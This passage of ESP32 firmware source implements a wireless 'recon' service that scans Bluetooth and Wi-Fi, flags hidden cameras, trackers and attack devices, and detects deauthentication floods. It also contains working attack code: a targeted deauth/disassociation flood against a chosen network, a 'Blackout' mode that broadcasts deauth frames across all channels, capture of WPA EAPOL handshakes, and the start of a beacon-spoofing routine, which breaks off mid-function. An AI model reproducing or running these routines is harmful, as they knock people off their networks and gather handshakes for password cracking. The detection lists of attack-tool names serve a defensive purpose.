    if (out_type && max_len > 0) out_type[0] = '\0';

    std::string name_lower = "";
    if (dev->haveName()) {
        name_lower = dev->getName();
        for (auto &c : name_lower) c = tolower(c);
    }

    std::string uuids_lower = "";
    if (dev->haveServiceUUID()) {
        size_t count = dev->getServiceUUIDCount();
        for (size_t i = 0; i < count; i++) {
            std::string uStr = dev->getServiceUUID(i).toString();
            for (auto &c : uStr) c = tolower(c);
            uuids_lower += uStr + " ";
        }
    }

    if (name_lower.find("gopro") != std::string::npos ||
        name_lower.find("hero") != std::string::npos ||
        name_lower.rfind("gp", 0) == 0 ||
        uuids_lower.find("fea6") != std::string::npos ||
        uuids_lower.find("fea5") != std::string::npos ||
        uuids_lower.find("b5f90001") != std::string::npos) {
        if (out_type) strncpy(out_type, "GoPro", max_len - 1);
        return true;
    }

    if (name_lower.find("insta360") != std::string::npos ||
        name_lower.find("insta 360") != std::string::npos ||
        name_lower.find("insta_") != std::string::npos ||
        name_lower.find("insta x") != std::string::npos ||
        name_lower.find("insta go") != std::string::npos) {
        if (out_type) strncpy(out_type, "Insta360", max_len - 1);
        return true;
    }

    if (name_lower.find("osmo") != std::string::npos ||
        name_lower.find("dji") != std::string::npos) {
        if (out_type) strncpy(out_type, "DJI Cam", max_len - 1);
        return true;
    }

    if (name_lower.find("sony") != std::string::npos ||
        name_lower.find("ilce-") != std::string::npos ||
        name_lower.find("dsc-") != std::string::npos ||
        name_lower.find("camera remote") != std::string::npos ||
        uuids_lower.find("fe60") != std::string::npos) {
        if (out_type) strncpy(out_type, "Sony Cam", max_len - 1);
        return true;
    }

    if (name_lower.find("canon") != std::string::npos ||
        name_lower.find("eos") != std::string::npos ||
        name_lower.find("powershot") != std::string::npos ||
        name_lower.find("br-e1") != std::string::npos ||
        uuids_lower.find("fe55") != std::string::npos) {
        if (out_type) strncpy(out_type, "Canon Cam", max_len - 1);
        return true;
    }

    if (name_lower.find("nikon") != std::string::npos ||
        name_lower.find("snapbridge") != std::string::npos ||
        uuids_lower.find("fe0e") != std::string::npos) {
        if (out_type) strncpy(out_type, "Nikon Cam", max_len - 1);
        return true;
    }

    if (name_lower.find("fujifilm") != std::string::npos ||
        name_lower.find("fuji") != std::string::npos ||
        uuids_lower.find("fe4a") != std::string::npos) {
        if (out_type) strncpy(out_type, "Fuji Cam", max_len - 1);
        return true;
    }

    if (name_lower.find("ray-ban") != std::string::npos ||
        name_lower.find("meta glass") != std::string::npos ||
        name_lower.find("rayban") != std::string::npos ||
        name_lower.find("spectacles") != std::string::npos ||
        name_lower.find("luxottica") != std::string::npos) {
        if (out_type) strncpy(out_type, "SmartGlass", max_len - 1);
        return true;
    }

    if (name_lower.find("tuya") != std::string::npos ||
        name_lower.find("ty_") != std::string::npos ||
        name_lower.find("smartcam") != std::string::npos ||
        name_lower.find("ipc_") != std::string::npos ||
        name_lower.find("spycam") != std::string::npos ||
        name_lower.find("minicamera") != std::string::npos ||
        name_lower.find("v380") != std::string::npos ||
        name_lower.find("lookcam") != std::string::npos ||
        name_lower.find("hdminicam") != std::string::npos ||
        name_lower.find("70mai") != std::string::npos ||
        name_lower.find("viofo") != std::string::npos ||
        name_lower.find("dashcam") != std::string::npos ||
        uuids_lower.find("fd50") != std::string::npos) {
        if (out_type) strncpy(out_type, "Spy/IPCam", max_len - 1);
        return true;
    }

    return false;
}

class ReconBLECallbacks : public NimBLEScanCallbacks {
    void onResult(const NimBLEAdvertisedDevice* dev) override {
        if (!dev) return;

        std::string addr_str = dev->getAddress().toString();
        const char* addr = addr_str.c_str();

        int idx = -1;
        for (int i = 0; i < ble_count; i++) {
            if (strcmp(ble_results[i].mac, addr) == 0) {
                idx = i;
                break;
            }
        }

        if (idx < 0) {
            if (ble_count >= MAX_BLE_RESULTS) return;
            idx = ble_count;
            BleDevice& new_dev = ble_results[idx];
            memset(&new_dev, 0, sizeof(BleDevice));
            strncpy(new_dev.mac, addr, sizeof(new_dev.mac) - 1);
            new_dev.mac[sizeof(new_dev.mac) - 1] = '\0';
            ble_count++;
        }

        BleDevice& d = ble_results[idx];
        d.rssi = dev->getRSSI();

        if (dev->haveName() && strlen(dev->getName().c_str()) > 0) {
            std::string nm = dev->getName();
            strncpy(d.name, nm.c_str(), sizeof(d.name) - 1);
            d.name[sizeof(d.name) - 1] = '\0';
        }

        if (!d.is_meshtastic) d.is_meshtastic = check_is_meshtastic(dev, d.mac, d.name);
        if (!d.is_meshcore)   d.is_meshcore   = check_is_meshcore(dev);
        if (!d.is_flipper)    d.is_flipper    = check_is_flipper(dev);
        if (!d.is_camera)     d.is_camera     = check_is_camera(dev, d.camera_type, sizeof(d.camera_type));
        if (!d.is_smarttag)   d.is_smarttag   = check_is_smarttag(dev);

        if (d.is_meshtastic || d.is_meshcore || d.is_flipper || d.is_camera) {
            d.is_airtag = false;
        } else if (!d.is_airtag) {
            d.is_airtag = check_is_airtag(dev);
        }

        Serial.printf("[RECON] BLE: %s \"%s\" RSSI:%d %s %s %s %s %s %s\n",
                      d.mac, d.name, d.rssi,
                      d.is_airtag ? "[AIRTAG]" : "",
                      d.is_smarttag ? "[SMARTTAG]" : "",
                      d.is_flipper ? "[FLIPPER]" : "",
                      d.is_meshtastic ? "[MESHTASTIC]" : "",
                      d.is_meshcore ? "[MESHCORE]" : "",
                      d.is_camera ? d.camera_type : "");
    }
};

static ReconBLECallbacks bleScanCB;

void recon_service_init(void) {
    Serial.println("[RECON] Service initialized");
}

void recon_request_wifi_scan(void) {
    flag_wifi_scan = true;
}

void recon_request_ble_scan(int duration_sec) {
    ble_scan_duration = duration_sec;
    flag_ble_scan = true;
}

void recon_request_deauth(const char* bssid, int channel) {
    strncpy(deauth_bssid, bssid, sizeof(deauth_bssid) - 1);
    deauth_bssid[sizeof(deauth_bssid) - 1] = '\0';
    deauth_channel = channel;
    flag_deauth = true;
}

void recon_request_stop(void) {
    flag_stop = true;
}

bool recon_is_scanning(void) {
    return state == RECON_WIFI_SCANNING || state == RECON_BLE_SCANNING;
}

bool recon_is_wifi_scanning(void) {
    return state == RECON_WIFI_SCANNING;
}

bool recon_is_ble_scanning(void) {
    return state == RECON_BLE_SCANNING;
}

bool recon_is_deauthing(void) {
    return state == RECON_DEAUTH_ACTIVE || state == RECON_DEAUTH_SENDING || state == RECON_DEAUTH_RESTORE;
}

int recon_wifi_count(void) { return wifi_count; }
int recon_ble_count(void)  { return ble_count; }
int recon_arp_count(void)  { return arp_count; }

const ReconWiFi* recon_get_wifi(int idx) {
    if (idx < 0 || idx >= wifi_count) return nullptr;
    return &wifi_results[idx];
}
const BleDevice* recon_get_ble(int idx) {
    if (idx < 0 || idx >= ble_count) return nullptr;
    return &ble_results[idx];
}
const ArpDevice* recon_get_arp_device(int idx) {
    if (idx < 0 || idx >= arp_count) return nullptr;
    return &arp_results[idx];
}

bool recon_is_arp_scanning(void)     { return state == RECON_ARP_SCANNING; }
bool recon_is_arp_waiting_wifi(void) { return state == RECON_ARP_SCANNING && arp_waiting_wifi; }
int  recon_arp_scan_progress(void)   { return arp_scan_idx; }
bool recon_is_ip_sniffing(void)   { return state == RECON_IP_SNIFFING; }
const char* recon_sniff_target_ip(void) { return sniff_target_ip; }
int recon_sniff_unique_ip_count(void)   { return sniff_unique_ip_count; }
const char* recon_sniff_get_ip(int idx) {
    if (idx < 0 || idx >= sniff_unique_ip_count) return "";
    return sniff_unique_ips[idx];
}

void recon_request_arp_scan(void) { flag_arp_scan = true; }
void recon_request_ip_sniff(const char* target_ip) {
    strncpy(sniff_target_ip, target_ip, sizeof(sniff_target_ip) - 1);
    sniff_target_ip[sizeof(sniff_target_ip) - 1] = '\0';
    flag_ip_sniff = true;
}

static void stop_ble_scan(void) {
    if (pBLEScan && pBLEScan->isScanning()) {
        pBLEScan->stop();
    }
    ble_scan_started = false;
}

static void start_wifi_scan(void) {
    Serial.println("[RECON] Starting WiFi scan");
    wifi_count = 0;

    if (pBLEScan && pBLEScan->isScanning()) {
        pBLEScan->stop();
        delay(30);
    }

    if (WiFi.getMode() != WIFI_STA && WiFi.getMode() != WIFI_AP_STA) {
        WiFi.mode(WIFI_STA);
        delay(50);
    }

    WiFi.scanDelete();
    WiFi.scanNetworks(true, true);
    wifi_scan_requested = true;
    state = RECON_WIFI_SCANNING;
}

static bool detect_camera_by_ssid(const char* ssid) {
    const char* keywords[] = {
        "cam", "ipc", "dvr", "nvr", "cctv", "hikvision", "dahua", "foscam",
        "reolink", "wyze", "tapo", "v380", "yoosee", "lookcam", "hiseeu",
        "vstarcam", "netcam", "webcam", "ipcam", "icsee", "xmeye", "eye4",
        "mipc", "autobot", "sricam", "wansview", "amcrest", "annke"
    };
    char lower[33];
    int len = strlen(ssid);
    for (int j = 0; j < len && j < 32; j++) lower[j] = tolower((unsigned char)ssid[j]);
    lower[len < 32 ? len : 32] = '\0';
    for (const char* kw : keywords) {
        if (strstr(lower, kw)) return true;
    }
    return false;
}

static bool detect_camera_by_oui(const char* bssid) {
    const char* ouis[] = {
        "44:A6:42","70:B3:17","9C:14:63","BC:AD:28","E0:50:8B","00:0F:7C",
        "E4:58:B8","CC:2D:83","C0:56:E3","44:19:B6",
        "00:0B:3F","3C:EF:8C","54:4A:16","90:02:A9","9C:B2:B2","BC:32:5B",
        "E8:AB:FA","A4:14:37","D8:9E:3F","E0:50:8B",
        "00:62:6E","E0:B9:E5","24:F5:A2",
        "D4:A6:51","18:69:D8","50:8A:06","68:57:2D","84:E1:53","EC:FA:BC",
        "BC:DD:C2","2C:3E:AB","44:17:93",
        "EC:71:DB","F4:DE:AF","00:E0:4C",
        "2C:AA:8E","A4:DA:22",
        "50:C7:BF","70:4F:57","98:DE:D0","C0:25:E9","D8:07:B6","E8:94:F6",
        "00:12:12","D4:34:6A","B0:F1:EC",
    };
    char upper_bssid[18];
    for (int i = 0; i < 17 && bssid[i]; i++) upper_bssid[i] = toupper((unsigned char)bssid[i]);
    upper_bssid[17] = '\0';
    for (const char* oui : ouis) {
        if (strncmp(upper_bssid, oui, 8) == 0) return true;
    }
    return false;
}

static bool check_wifi_threat(const char* ssid, const char* bssid, wifi_auth_mode_t auth, char* out_threat, size_t max_len) {
    if (out_threat && max_len > 0) out_threat[0] = '\0';

    char lower_ssid[33];
    int len = strlen(ssid);
    for (int j = 0; j < len && j < 32; j++) lower_ssid[j] = tolower((unsigned char)ssid[j]);
    lower_ssid[len < 32 ? len : 32] = '\0';

    char upper_bssid[18];
    for (int i = 0; i < 17 && bssid[i]; i++) upper_bssid[i] = toupper((unsigned char)bssid[i]);
    upper_bssid[17] = '\0';

    if (strstr(lower_ssid, "pineapple") || strstr(lower_ssid, "hak5") ||
        strncmp(upper_bssid, "00:C0:CA", 8) == 0 || strncmp(upper_bssid, "00:13:EF", 8) == 0) {
        if (out_threat) strncpy(out_threat, "Pineapple", max_len - 1);
        return true;
    }

    if (strstr(lower_ssid, "pwned") || strstr(lower_ssid, "deauther") ||
        strstr(lower_ssid, "deauth_ap") || strstr(lower_ssid, "wlan_deauth")) {
        if (out_threat) strncpy(out_threat, "Deauther", max_len - 1);
        return true;
    }

    if (strstr(lower_ssid, "marauder") || strstr(lower_ssid, "blackmagic")) {
        if (out_threat) strncpy(out_threat, "Marauder", max_len - 1);
        return true;
    }

    if (strstr(lower_ssid, "pwnagotchi") || strncmp(lower_ssid, "pwn_", 4) == 0) {
        if (out_threat) strncpy(out_threat, "Pwnagotchi", max_len - 1);
        return true;
    }

    if (auth == WIFI_AUTH_OPEN) {
        if (strstr(lower_ssid, "freewifi") || strstr(lower_ssid, "free_wifi") ||
            strstr(lower_ssid, "free public wifi") || strstr(lower_ssid, "coffeeshop") ||
            strstr(lower_ssid, "xfinitywifi") || strstr(lower_ssid, "googleguest")) {
            if (out_threat) strncpy(out_threat, "EvilTwin", max_len - 1);
            return true;
        }
    }

    if (detect_camera_by_ssid(ssid) || detect_camera_by_oui(bssid) ||
        strncmp(lower_ssid, "mv", 2) == 0 || strstr(lower_ssid, "smartlife") ||
        strstr(lower_ssid, "tuya") || strstr(lower_ssid, "lookcam") ||
        strstr(lower_ssid, "hdminicam") || strstr(lower_ssid, "v380") ||
        strstr(lower_ssid, "spycam") || strstr(lower_ssid, "minicamera") ||
        strstr(lower_ssid, "70mai") || strstr(lower_ssid, "viofo")) {
        if (out_threat) strncpy(out_threat, "Spy/IPCam", max_len - 1);
        return true;
    }

    return false;
}

static void poll_wifi_scan(void) {
    int16_t result = WiFi.scanComplete();
    if (result == WIFI_SCAN_RUNNING) return;

    if (result == WIFI_SCAN_FAILED) {
        Serial.println("[RECON] WiFi scan failed");
        state = RECON_IDLE;
        wifi_scan_requested = false;
        return;
    }

    int n = (result > MAX_WIFI_RESULTS) ? MAX_WIFI_RESULTS : result;
    for (int i = 0; i < n; i++) {
        ReconWiFi& net = wifi_results[i];
        strncpy(net.ssid, WiFi.SSID(i).c_str(), sizeof(net.ssid) - 1);
        net.ssid[sizeof(net.ssid) - 1] = '\0';
        snprintf(net.bssid, sizeof(net.bssid), "%s", WiFi.BSSIDstr(i).c_str());
        net.rssi = WiFi.RSSI(i);
        net.channel = WiFi.channel(i);
        strncpy(net.auth, auth_type_str(WiFi.encryptionType(i)), sizeof(net.auth) - 1);
        net.auth[sizeof(net.auth) - 1] = '\0';
        net.is_suspicious = check_wifi_threat(net.ssid, net.bssid, WiFi.encryptionType(i), net.threat_type, sizeof(net.threat_type));
        if (net.is_suspicious) {
            Serial.printf("[RECON] !!! ROGUE/SPY WIFI DETECTED: %s (%s) [%s] CH%d %ddBm\n",
                net.ssid, net.bssid, net.threat_type, net.channel, net.rssi);
        }
    }
    wifi_count = n;
    WiFi.scanDelete();
    wifi_scan_requested = false;
    state = RECON_IDLE;
    Serial.printf("[RECON] WiFi scan complete: %d networks\n", wifi_count);
}

static void start_ble_scan(void) {
    Serial.println("[RECON] Starting BLE scan");
    ble_count = 0;

    if (state == RECON_WIFI_SCANNING || WiFi.scanComplete() == WIFI_SCAN_RUNNING) {
        WiFi.scanDelete();
    }
    if (WiFi.getMode() != WIFI_OFF) {
        WiFi.mode(WIFI_OFF);
        delay(50);
    }

    if (!NimBLEDevice::isInitialized()) {
        NimBLEDevice::init("SCR-Scan");
    }

    pBLEScan = NimBLEDevice::getScan();
    if (pBLEScan->isScanning()) {
        pBLEScan->stop();
        delay(20);
    }
    pBLEScan->setScanCallbacks(&bleScanCB, false);
    pBLEScan->setActiveScan(true);
    pBLEScan->setInterval(100);
    pBLEScan->setWindow(99);

    ble_scan_target_duration = ble_scan_duration;
    pBLEScan->start(ble_scan_target_duration * 1000, false);
    ble_scan_started = true;
    ble_scan_start_ms = millis();
    state = RECON_BLE_SCANNING;
}

static void sort_ble_results(void) {
    if (ble_count <= 1) return;
    for (int i = 0; i < ble_count - 1; i++) {
        for (int j = i + 1; j < ble_count; j++) {
            bool target_i = ble_results[i].is_meshtastic || ble_results[i].is_meshcore ||
                             ble_results[i].is_flipper || ble_results[i].is_camera ||
                             ble_results[i].is_smarttag || ble_results[i].is_airtag;
            bool target_j = ble_results[j].is_meshtastic || ble_results[j].is_meshcore ||
                             ble_results[j].is_flipper || ble_results[j].is_camera ||
                             ble_results[j].is_smarttag || ble_results[j].is_airtag;

            if ((target_j && !target_i) ||
                (target_j == target_i && ble_results[j].rssi > ble_results[i].rssi)) {
                BleDevice tmp = ble_results[i];
                ble_results[i] = ble_results[j];
                ble_results[j] = tmp;
            }
        }
    }
}

static void poll_ble_scan(void) {
    if (!pBLEScan) {
        state = RECON_IDLE;
        return;
    }
    if (!pBLEScan->isScanning()) {
        stop_ble_scan();
        sort_ble_results();
        state = RECON_IDLE;
        Serial.printf("[RECON] BLE scan complete: %d devices (sorted)\n", ble_count);
    }
}

static void start_deauth(void) {
    was_web_server_active = web_server_is_active();
    web_server_stop();
    Serial.printf("[RECON] Starting deauth: BSSID=%s CH=%d\n", deauth_bssid, deauth_channel);

    uint8_t bssid_bytes[6];
    parse_bssid(deauth_bssid, bssid_bytes);

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    vTaskDelay(pdMS_TO_TICKS(50));

    WiFi.disconnect(false);
    WiFi.softAPdisconnect(true);
    vTaskDelay(pdMS_TO_TICKS(100));

    WiFi.mode(WIFI_AP_STA);
    vTaskDelay(pdMS_TO_TICKS(100));

    WiFi.softAP("SCR_Scan", nullptr, deauth_channel, 0, 4);
    vTaskDelay(pdMS_TO_TICKS(100));

    esp_wifi_set_channel(deauth_channel, WIFI_SECOND_CHAN_NONE);
    esp_wifi_set_max_tx_power(78);

    esp_wifi_set_promiscuous(true);
    wifi_promiscuous_filter_t filt = { .filter_mask = WIFI_PROMIS_FILTER_MASK_ALL };
    esp_wifi_set_promiscuous_filter(&filt);

    memset(deauth_frame   + 4,  0xFF, 6);
    memcpy(deauth_frame   + 10, bssid_bytes, 6);
    memcpy(deauth_frame   + 16, bssid_bytes, 6);
    memset(disassoc_frame + 4,  0xFF, 6);
    memcpy(disassoc_frame + 10, bssid_bytes, 6);
    memcpy(disassoc_frame + 16, bssid_bytes, 6);

    deauth_reason_idx  = 0;
    deauth_burst_count = 0;
    deauth_frames_sent = 0;
    deauth_last_burst_ms = 0;
    state = RECON_DEAUTH_SENDING;
    Serial.println("[RECON] Deauth ready — WIFI_IF_STA mode active");
}

static void poll_deauth(void) {
    uint32_t now = millis();
    if (now - deauth_last_burst_ms < 35) return;
    deauth_last_burst_ms = now;

    deauth_burst_count++;
    if (deauth_burst_count % 20 == 0) {
        deauth_reason_idx = (deauth_reason_idx + 1) % 5;
        uint8_t rc = deauth_reason_codes[deauth_reason_idx];
        deauth_frame[24]   = rc;
        disassoc_frame[24] = rc;
    }

    uint16_t seq = random(0, 4096);
    uint8_t seq_high = (seq >> 4) & 0xFF;
    uint8_t seq_low = ((seq & 0x0F) << 4);

    deauth_frame[22] = seq_high;
    deauth_frame[23] = seq_low;
    disassoc_frame[22] = seq_high;
    disassoc_frame[23] = seq_low;

    esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame,   sizeof(deauth_frame),   false);
    vTaskDelay(1 / portTICK_PERIOD_MS);
    esp_wifi_80211_tx(WIFI_IF_AP, disassoc_frame, sizeof(disassoc_frame), false);
    vTaskDelay(1 / portTICK_PERIOD_MS);

    uint8_t swapped_deauth[26],  swapped_disassoc[26];
    memcpy(swapped_deauth,   deauth_frame,   26);
    memcpy(swapped_disassoc, disassoc_frame, 26);

    memcpy(swapped_deauth   + 4,  deauth_frame + 10, 6);
    memset(swapped_deauth   + 10, 0xFF, 6);
    memcpy(swapped_disassoc + 4,  disassoc_frame + 10, 6);
    memset(swapped_disassoc + 10, 0xFF, 6);

    uint16_t seq2 = random(0, 4096);
    swapped_deauth[22] = (seq2 >> 4) & 0xFF;
    swapped_deauth[23] = ((seq2 & 0x0F) << 4);
    swapped_disassoc[22] = swapped_deauth[22];
    swapped_disassoc[23] = swapped_deauth[23];

    esp_wifi_80211_tx(WIFI_IF_AP, swapped_deauth,   26, false);
    vTaskDelay(1 / portTICK_PERIOD_MS);
    esp_wifi_80211_tx(WIFI_IF_AP, swapped_disassoc, 26, false);
    deauth_frames_sent += 4;
}

static void stop_deauth_and_restore(void) {
    Serial.printf("[RECON] Deauth stopped after %d frames. Restoring WiFi...\n", deauth_frames_sent);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    esp_wifi_set_promiscuous(false);
    vTaskDelay(pdMS_TO_TICKS(100));

    WiFi.softAPdisconnect(true);
    WiFi.disconnect(false);
    vTaskDelay(pdMS_TO_TICKS(100));

    if (was_web_server_active) {
        web_server_init();
    } else {
        WiFi.mode(WIFI_OFF);
    }
    deauth_frames_sent = 0;
    state = RECON_IDLE;
}

static void IRAM_ATTR promisc_cb(void *buf, wifi_promiscuous_pkt_type_t type) {
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
    uint8_t *frame = pkt->payload;
    uint16_t len   = pkt->rx_ctrl.sig_len;

    if (type == WIFI_PKT_MGMT) {
        uint8_t subtype = (frame[0] >> 4) & 0x0F;
        sniffer_packets++;

        uint8_t ch = (uint8_t)pkt->rx_ctrl.channel;
        if (ch >= 1 && ch <= 13) channel_packets[ch]++;

        if (subtype == 0x0C || subtype == 0x0A) {
            deauth_detected_count++;
            uint32_t now = millis();
            int8_t rssi = (int8_t)pkt->rx_ctrl.rssi;

            DeauthEvent ev;
            memcpy(ev.src, frame + 10, 6);
            memcpy(ev.dst, frame + 4, 6);
            memcpy(ev.bssid, frame + 16, 6);
            ev.subtype = subtype;
            ev.time = now;

            DeauthEventExt evx;
            memcpy(evx.src, ev.src, 6);
            memcpy(evx.dst, ev.dst, 6);
            memcpy(evx.bssid, ev.bssid, 6);
            evx.subtype      = subtype;
            evx.time         = now;
            evx.rssi         = rssi;
            evx.channel      = ch;
            evx.burst_count  = get_burst_count(ev.src, now);
            evx.is_broadcast = (ev.dst[0]==0xFF && ev.dst[1]==0xFF && ev.dst[2]==0xFF);
            evx.est_distance_m = estimate_distance(rssi);

            const char* v = lookup_oui(ev.src);
            strncpy(evx.vendor, v, sizeof(evx.vendor)-1);
            evx.vendor[sizeof(evx.vendor)-1] = '\0';

            find_suspect(rssi, now, evx.suspect_mac, evx.suspect_type);

            deauth_log[deauth_log_index] = ev;
            deauth_log_ext[deauth_log_index] = evx;
            deauth_log_index = (deauth_log_index + 1) % MAX_DEAUTH_EVENTS;
            if (deauth_log_count < MAX_DEAUTH_EVENTS) deauth_log_count++;
            deauth_log_pending = true;

            if (deauth_shield_active && !evx.is_broadcast) {
                deauth_shield_channel_lock_ms = now;
                deauth_shield_locked_channel = ch;
                send_reauth_response(ev.bssid, ev.dst);
            }
        } else {

            const uint8_t* src_mac = frame + 10;
            int8_t rssi = (int8_t)pkt->rx_ctrl.rssi;
            suspect_window_push(src_mac, rssi, subtype, millis());
        }

        if (bitgotchi_active && subtype == 0x08 && len > 16) {
            if (memcmp(frame + 10, PWNGRID_MAC, 6) == 0) {
                bitgotchi_friends++;
                bitgotchi_new_event = true;
            } else {
                char ssid[33];
                bitgotchi_parse_ssid(frame, len, ssid, sizeof(ssid));
                if (strlen(ssid) > 0) {
                    bool known = false;
                    for (int i = 0; i < bitgotchi_ap_count; i++) {
                        if (strcmp(bitgotchi_aps[i], ssid) == 0) {
                            known = true;
                            break;
                        }
                    }
                    if (!known) {
                        if (bitgotchi_ap_count < BITGOTCHI_MAX_APS) {
                            strncpy(bitgotchi_aps[bitgotchi_ap_count], ssid, 32);
                            bitgotchi_aps[bitgotchi_ap_count][32] = '\0';
                            bitgotchi_ap_count++;
                        }
                        strncpy(bitgotchi_pending_ssid, ssid, 32);
                        bitgotchi_pending_ssid[32] = '\0';
                        bitgotchi_new_ap_pending = true;
                        bitgotchi_new_event = true;
                    }
                }
            }
        }
    }

    if (bitgotchi_active && (type == WIFI_PKT_DATA || type == WIFI_PKT_MGMT)) {
        if (bitgotchi_is_eapol(frame, len)) {
            if (!eapol_pending) {
                uint16_t copy_len = (len > EAPOL_BUF_SIZE) ? EAPOL_BUF_SIZE : len;
                memcpy(eapol_frame_buf, frame, copy_len);
                eapol_frame_len = copy_len;
                eapol_pending = true;
            }
            bitgotchi_handshakes++;
            bitgotchi_new_event = true;
        }
    }

    if (bitgotchi_active && bitgotchi_mode == BITGOTCHI_HYBRID && type == WIFI_PKT_DATA && len >= 26) {
        uint8_t fc0 = frame[0];
        uint8_t fc1 = frame[1];
        bool to_ds   = (fc1 & 0x01) != 0;
        bool from_ds = (fc1 & 0x02) != 0;
        if (to_ds && !from_ds && !bitgotchi_new_assoc_pending) {
            memcpy(pending_assoc_bssid,  frame + 16, 6);
            memcpy(pending_assoc_client, frame + 10, 6);
            bitgotchi_new_assoc_pending = true;
        }
    }
}

static void start_deauth_all(void) {
    was_web_server_active = web_server_is_active();
    Serial.println("[RECON] Blackout: deauth all channels");
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    esp_wifi_set_promiscuous(true);
    blackout_current_ch = 1;
    blackout_ch_time = millis();
    deauth_frames_sent = 0;
    esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);

    memset(deauth_frame + 4, 0xFF, 6);
    memset(deauth_frame + 10, 0xFF, 6);
    memset(deauth_frame + 16, 0xFF, 6);

    state = RECON_DEAUTH_ALL;
}

static void poll_deauth_all(void) {
    uint32_t now = millis();
    if (now - deauth_last_burst_ms < 30) return;
    deauth_last_burst_ms = now;

    for (int i = 0; i < 5; i++) {
        esp_wifi_80211_tx(WIFI_IF_STA, deauth_frame, sizeof(deauth_frame), false);
    }
    deauth_frames_sent += 5;

    if (now - blackout_ch_time > 500) {
        blackout_current_ch++;
        if (blackout_current_ch > 13) blackout_current_ch = 1;
        esp_wifi_set_channel(blackout_current_ch, WIFI_SECOND_CHAN_NONE);
        blackout_ch_time = now;
    }
}

static void start_sniffer(int ch) {
    was_web_server_active = web_server_is_active();
    Serial.printf("[RECON] Sniffer starting CH=%d\n", ch);
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(promisc_cb);
    sniffer_packets = 0;
    deauth_detected_count = 0;
    sniffer_hopping = (ch == 0);
    sniffer_channel = (ch == 0) ? 1 : ch;
    esp_wifi_set_channel(sniffer_channel, WIFI_SECOND_CHAN_NONE);
    sniffer_hop_time = millis();
    state = RECON_SNIFFING;
}

static void send_reauth_response(const uint8_t* bssid, const uint8_t* client) {

    uint8_t auth_resp[30] = {
        0xB0, 0x00,
        0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00,
        0x00, 0x00,
        0x02, 0x00,
        0x00, 0x00
    };
    memcpy(auth_resp + 4,  client, 6);
    memcpy(auth_resp + 10, bssid,  6);
    memcpy(auth_resp + 16, bssid,  6);

    uint16_t seq = random(0, 4096);
    auth_resp[22] = (seq >> 4) & 0xFF;
    auth_resp[23] = ((seq & 0x0F) << 4);

    esp_wifi_80211_tx(WIFI_IF_AP, auth_resp, sizeof(auth_resp), false);
    deauth_shield_frames_sent++;

    uint8_t assoc_resp[32] = {
        0x10, 0x00,
        0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00,
        0x11, 0x04,
        0x00, 0x00,
        0x01, 0xC0
    };
    memcpy(assoc_resp + 4,  client, 6);
    memcpy(assoc_resp + 10, bssid,  6);
    memcpy(assoc_resp + 16, bssid,  6);
    assoc_resp[22] = (seq >> 4) & 0xFF;
    assoc_resp[23] = ((seq & 0x0F) << 4);

    esp_wifi_80211_tx(WIFI_IF_AP, assoc_resp, sizeof(assoc_resp), false);
    deauth_shield_frames_sent++;
}

static void poll_sniffer(void) {
    uint32_t now = millis();

    if (deauth_shield_channel_lock_ms > 0) {
        if (now - deauth_shield_channel_lock_ms < 3000) {
            return;
        } else {
            deauth_shield_channel_lock_ms = 0;
            deauth_shield_locked_channel = 0;
        }
    }

    if (!sniffer_hopping) return;
    if (now - sniffer_hop_time > 200) {
        sniffer_channel++;
        if (sniffer_channel > 13) sniffer_channel = 1;
        esp_wifi_set_channel(sniffer_channel, WIFI_SECOND_CHAN_NONE);
        sniffer_hop_time = now;
    }
}

void recon_set_deauth_shield(bool enable) {
    deauth_shield_active = enable;
    if (!enable) {
        deauth_shield_channel_lock_ms = 0;
        deauth_shield_locked_channel = 0;
    }
    Serial.printf("[RECON] Deauth Shield: %s\n", enable ? "ENABLED (ACTIVE DEFENSE)" : "DISABLED");
}

bool recon_is_deauth_shield_active(void) {
    return deauth_shield_active;
}

uint32_t recon_get_deauth_shield_frames(void) {
    return deauth_shield_frames_sent;
}

static void start_deauth_detect(void) {
    was_web_server_active = web_server_is_active();
    Serial.println("[RECON] Deauth detector starting");
    recon_clear_deauth_events();
    deauth_shield_frames_sent = 0;
    deauth_shield_channel_lock_ms = 0;
    deauth_shield_locked_channel = 0;
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_AP_STA);
    WiFi.disconnect();
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(promisc_cb);
    deauth_detected_count = 0;
    sniffer_packets = 0;
    sniffer_hopping = true;
    sniffer_channel = 1;
    esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);
    sniffer_hop_time = millis();
    state = RECON_DEAUTH_DETECTING;
}

static void send_beacon(const char* ssid, uint8_t ch) {
    if (!ssid || ssid[0] == '\0') return;

    wifi_mode_t cur_mode;
    if (esp_wifi_get_mode(&cur_mode) != ESP_OK || (cur_mode != WIFI_MODE_STA && cur_mode != WIFI_MODE_APSTA)) {
        return;
    }

    uint32_t hash = 5381;
    for (int i = 0; ssid[i] != '\0'; i++) {
        hash = ((hash << 5) + hash) + (uint8_t)ssid[i];
    }
    uint8_t mac[6];
    mac[0] = 0x02;
    mac[1] = 0xDE;
    mac[2] = (hash & 0xFF000000) >> 24;
    mac[3] = (hash & 0x00FF0000) >> 16;
    mac[4] = (hash & 0x0000FF00) >> 8;
    mac[5] = (hash & 0x000000FF);

    uint8_t packet[128];
    int idx = 0;

    packet[idx++] = 0x80; packet[idx++] = 0x00;
    packet[idx++] = 0x00; packet[idx++] = 0x00;
    memset(packet + idx, 0xFF, 6); idx += 6;
    memcpy(packet + idx, mac, 6); idx += 6;
    memcpy(packet + idx, mac, 6); idx += 6;
